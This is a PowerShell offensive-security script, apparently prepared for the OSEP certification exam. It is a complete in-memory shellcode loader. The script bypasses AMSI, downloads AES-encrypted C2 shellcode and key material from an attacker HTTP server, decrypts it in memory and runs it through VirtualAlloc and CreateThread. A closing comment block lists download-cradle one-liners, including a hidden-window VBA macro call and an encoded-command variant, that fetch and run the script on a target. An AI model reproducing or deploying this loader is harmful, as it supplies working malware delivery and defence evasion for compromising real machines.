<#
╔══════════════════════════════════════════════════════════════════════════════╗
║         POWERSHELL DOWNLOAD CRADLE — OSEP EXAM READY                         ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  What this does:                                                             ║
║  1. Bypasses AMSI (built-in, runs first)                                    ║
║  2. Downloads AES-encrypted shellcode from YOUR Python HTTP server           ║
║  3. Downloads the AES key material from YOUR server                          ║
║  4. Decrypts in memory — nothing touches disk                                ║
║  5. Executes via VirtualAlloc + CreateThread (reflection-based)              ║
║                                                                              ║
║  C2: Adaptix shellcode                                                       ║
║  Hosting: Python HTTP server (python3 -m http.server 80)                     ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  SETUP (on Kali):                                                            ║
║    Step 1: python3 aes_encoder.py agent.bin -p "P@ss" -s                     ║
║            (the -s flag saves encrypted.bin to disk)                         ║
║    Step 2: python3 -m http.server 80                                         ║
║    Step 3: On target, run the one-liner at the bottom of this file           ║
║                                                                              ║
║  TWO MODES:                                                                  ║
║    Mode A: Shellcode embedded (paste arrays — like ps_runner_reflection.ps1) ║
║    Mode B: Shellcode downloaded from HTTP (this file's primary use)          ║
╚══════════════════════════════════════════════════════════════════════════════╝
#>

# ============================================================
# CONFIG — Change these for your environment
# ============================================================
$LHOST = "192.168.45.175"                 # <-- YOUR Kali IP
$LPORT = "80"                             # <-- Python HTTP server port
$SHELLCODE_URL = "http://${LHOST}:${LPORT}/encrypted.bin"
$KEY_URL = "http://${LHOST}:${LPORT}/keydata.txt"

# If NOT using download mode, set password here and paste shellcode below
$FALLBACK_PASSWORD = "OSEPPassword2024!"
$FALLBACK_ITERATIONS = 100000

# ============================================================
# AMSI BYPASS — Silent, runs before anything else
# ============================================================
# Method: amsiContext zeroing (avoids the heavily-signatured "amsiInitFailed" string)
try {
    $t = [Ref].Assembly.GetTypes() | ForEach-Object { if ($_.Name -like '*iUtils') { $_ } }
    $t.GetFields('NonPublic,Static') | Where-Object { $_.Name -like '*Context' } |
        ForEach-Object { $_.SetValue($null, [IntPtr]::Zero) }
} catch {}

# ============================================================
# REFLECTION HELPERS (Same as ps_runner_reflection.ps1)
# ============================================================
# Compact versions — same logic, fewer lines

function LF {  # LookupFunc
    param([String]$m, [String]$f)
    $asm = ([AppDomain]::CurrentDomain.GetAssemblies() |
        Where-Object { $_.GlobalAssemblyCache -And $_.Location.Split('\\')[-1] -eq 'System.dll' })
    $u = $asm.GetType('Microsoft.Win32.UnsafeNativeMethods')
    $h = $u.GetMethod('GetModuleHandle').Invoke($null, @($m))
    $hr = New-Object System.Runtime.InteropServices.HandleRef((New-Object IntPtr), $h)
    $u.GetMethod('GetProcAddress',
        [Type[]]@([System.Runtime.InteropServices.HandleRef], [String])
    ).Invoke($null, @($hr, $f))
}

function GDT {  # getDelegateType
    param([Type[]]$p, [Type]$r = [Void])
    $tb = [AppDomain]::CurrentDomain.DefineDynamicAssembly(
        (New-Object System.Reflection.AssemblyName('D')),
        [System.Reflection.Emit.AssemblyBuilderAccess]::Run
    ).DefineDynamicModule('M', $false).DefineType(
        'T', 'Class,Public,Sealed,AnsiClass,AutoClass', [System.MulticastDelegate]
    )
    $tb.DefineConstructor('RTSpecialName,HideBySig,Public',
        [System.Reflection.CallingConventions]::Standard, $p
    ).SetImplementationFlags('Runtime,Managed')
    $tb.DefineMethod('Invoke', 'Public,HideBySig,NewSlot,Virtual', $r, $p
    ).SetImplementationFlags('Runtime,Managed')
    $tb.CreateType()
}

# ============================================================
# AES DECRYPTION
# ============================================================
function Decrypt-AES {
    param([Byte[]]$ct, [String]$pw, [Byte[]]$salt, [Byte[]]$iv, [Int]$iter)
    $kdf = New-Object System.Security.Cryptography.Rfc2898DeriveBytes(
        $pw, $salt, $iter, [System.Security.Cryptography.HashAlgorithmName]::SHA256)
    $aes = [System.Security.Cryptography.Aes]::Create()
    $aes.Key = $kdf.GetBytes(32)
    $aes.IV = $iv
    $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    $pt = $aes.CreateDecryptor().TransformFinalBlock($ct, 0, $ct.Length)
    $aes.Dispose(); $kdf.Dispose()
    return $pt
}

# ============================================================
# MODE B: DOWNLOAD ENCRYPTED SHELLCODE FROM HTTP SERVER
# ============================================================
# The aes_encoder.py with -s flag creates:
#   encrypted.bin  — raw encrypted shellcode bytes
#   keydata.txt    — password|iterations|salt_hex|iv_hex
#
# This is stealthier than embedding arrays (smaller script, looks cleaner)

function Get-ShellcodeFromHTTP {
    $wc = New-Object System.Net.WebClient
    
    # Download encrypted shellcode as raw bytes
    $encBytes = $wc.DownloadData($SHELLCODE_URL)
    
    # Download key material (format: password|iterations|salt_hex|iv_hex)
    $keyRaw = $wc.DownloadString($KEY_URL).Trim()
    $parts = $keyRaw.Split('|')
    
    $password   = $parts[0]
    $iterations = [Int]$parts[1]
    $salt       = [byte[]] -split ($parts[2] -replace '..', '0x$& ') 
    $iv         = [byte[]] -split ($parts[3] -replace '..', '0x$& ')
    
    return Decrypt-AES -ct $encBytes -pw $password -salt $salt -iv $iv -iter $iterations
}

# ============================================================
# MODE A: EMBEDDED SHELLCODE (Fallback)
# ============================================================
# Paste output from: python3 aes_encoder.py agent.bin -p "P@ss" -o powershell

function Get-ShellcodeEmbedded {
    [Byte[]] $salt = @(
        0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
        0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
    )
    [Byte[]] $iv = @(
        0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
        0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
    )
    [Byte[]] $enc = @(
        0x00,0x01,0x02,0x03  # <-- REPLACE with your encrypted shellcode
    )
    return Decrypt-AES -ct $enc -pw $FALLBACK_PASSWORD -salt $salt -iv $iv -iter $FALLBACK_ITERATIONS
}

# ============================================================
# CHOOSE MODE — Toggle which one to use
# ============================================================
# Set to $true for download mode, $false for embedded mode
$USE_DOWNLOAD_MODE = $true

if ($USE_DOWNLOAD_MODE) {
    try {
        $sc = Get-ShellcodeFromHTTP
    } catch {
        # If download fails, fall back to embedded
        $sc = Get-ShellcodeEmbedded
    }
} else {
    $sc = Get-ShellcodeEmbedded
}

# ============================================================
# EXECUTE SHELLCODE — Reflection-based (no Add-Type)
# ============================================================
# Resolve APIs
$VA = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    (LF "kernel32.dll" "VirtualAlloc"),
    (GDT @([IntPtr],[UInt32],[UInt32],[UInt32]) ([IntPtr]))
)
$CT = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    (LF "kernel32.dll" "CreateThread"),
    (GDT @([IntPtr],[UInt32],[IntPtr],[IntPtr],[UInt32],[IntPtr]) ([IntPtr]))
)
$WFSO = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    (LF "kernel32.dll" "WaitForSingleObject"),
    (GDT @([IntPtr],[Int32]) ([Int32]))
)

# Allocate → Copy → Execute
$m = $VA.Invoke([IntPtr]::Zero, [UInt32]$sc.Length, [UInt32]0x3000, [UInt32]0x40)
[System.Runtime.InteropServices.Marshal]::Copy($sc, 0, $m, $sc.Length)
$t = $CT.Invoke([IntPtr]::Zero, [UInt32]0, $m, [IntPtr]::Zero, [UInt32]0, [IntPtr]::Zero)
$WFSO.Invoke($t, [Int32]0xFFFFFFFF) | Out-Null

<#
╔══════════════════════════════════════════════════════════════════════════════╗
║                         ONE-LINERS FOR THE EXAM                              ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  STANDARD DOWNLOAD CRADLE:                                                   ║
║    powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString(  ║
║      'http://192.168.45.175/ps_runner_cradle.ps1')"                         ║
║                                                                              ║
║  FROM CMD (double-escape quotes):                                            ║
║    powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString(  ║
║      'http://192.168.45.175/ps_runner_cradle.ps1')"                         ║
║                                                                              ║
║  FROM MACRO (VBA Shell call):                                                ║
║    Shell "powershell -ep bypass -w hidden -c ""IEX(New-Object              ║
║      Net.WebClient).DownloadString('http://192.168.45.175/c.ps1')"""        ║
║                                                                              ║
║  ENCODED VERSION (bypasses special char issues):                             ║
║    # On Kali, generate base64:                                               ║
║    cat cradle_oneliner.ps1 | iconv -t UTF-16LE | base64 -w0                 ║
║    # On target:                                                              ║
║    powershell -ep bypass -enc <base64_string>                               ║
║                                                                              ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  KALI SETUP:                                                                 ║
║    # Terminal 1: Host the files                                              ║
║    cd /path/to/payloads && python3 -m http.server 80                        ║
║                                                                              ║
║    # Terminal 2: Adaptix C2 (listening for beacon)                           ║
║    # Already running with your listener from Session 1                       ║
╚══════════════════════════════════════════════════════════════════════════════╝
#>
